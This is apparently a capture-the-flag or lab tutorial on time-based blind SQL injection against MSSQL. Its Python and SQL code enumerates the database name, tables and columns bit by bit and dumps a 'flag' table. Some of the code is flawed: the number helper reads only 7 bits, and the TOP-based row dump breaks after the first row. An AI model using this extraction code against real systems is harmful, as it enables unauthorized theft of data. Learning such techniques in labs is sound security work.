# Data Extraction

When nothing is known about the query, enumerate database, tables, columns and rows in turn. Reuse the time-based oracle(q) with the SQL-Anding helpers (bisection works too). With time-based injections the optimizing algorithms matter: 7 requests (around 7 seconds) per character versus 100+ seconds for a linear loop.

---

## 1. Helper Functions

```python
def dumpNumber(q):
    n = 0
    for p in range(7):
        if oracle(f"({q})&{2**p}>0"):
            n |= 2**p
    return n

def dumpString(q, length):
    val = ""
    for i in range(1, length + 1):
        c = 0
        for p in range(7):
            if oracle(f"ASCII(SUBSTRING(({q}),{i},1))&{2**p}>0"):
                c |= 2**p
        val += chr(c)
    return val
```

---

## 2. Current Database Name

```python
db_name_length = dumpNumber("LEN(DB_NAME())")
db_name = dumpString("DB_NAME()", db_name_length)
print(db_name)       # e.g. digcraft
```

---

## 3. Enumerate Tables

MSSQL has no LIMIT/OFFSET shorthand, so use ORDER BY ... OFFSET n ROWS FETCH NEXT 1 ROWS ONLY.

```sql
SELECT COUNT(*) FROM information_schema.tables WHERE TABLE_CATALOG='digcraft';

SELECT LEN(table_name) FROM information_schema.tables
WHERE table_catalog='digcraft' ORDER BY table_name OFFSET 0 ROWS FETCH NEXT 1 ROWS ONLY;
```

```python
num_tables = dumpNumber("SELECT COUNT(*) FROM information_schema.tables WHERE TABLE_CATALOG='digcraft'")
for i in range(num_tables):
    tl = dumpNumber(f"select LEN(table_name) from information_schema.tables where table_catalog='digcraft' order by table_name offset {i} rows fetch next 1 rows only")
    print(dumpString(f"select table_name from information_schema.tables where table_catalog='digcraft' order by table_name offset {i} rows fetch next 1 rows only", tl))
```

---

## 4. Enumerate Columns

```python
num_columns = dumpNumber("select count(column_name) from INFORMATION_SCHEMA.columns where table_name='flag' and table_catalog='digcraft'")
for i in range(num_columns):
    cl = dumpNumber(f"select LEN(column_name) from INFORMATION_SCHEMA.columns where table_name='flag' and table_catalog='digcraft' order by column_name offset {i} rows fetch next 1 rows only")
    print(dumpString(f"select column_name from INFORMATION_SCHEMA.columns where table_name='flag' and table_catalog='digcraft' order by column_name offset {i} rows fetch next 1 rows only", cl))
```

---

## 5. Dump the Values

A table and column may share a name, so select flag from flag is valid.

```python
rows = dumpNumber("select COUNT(*) from flag")
for i in range(rows):
    vl = dumpNumber(f"select TOP {i+1} LEN(flag) from flag")
    print(dumpString(f"select top {i+1} flag from flag", vl))
```
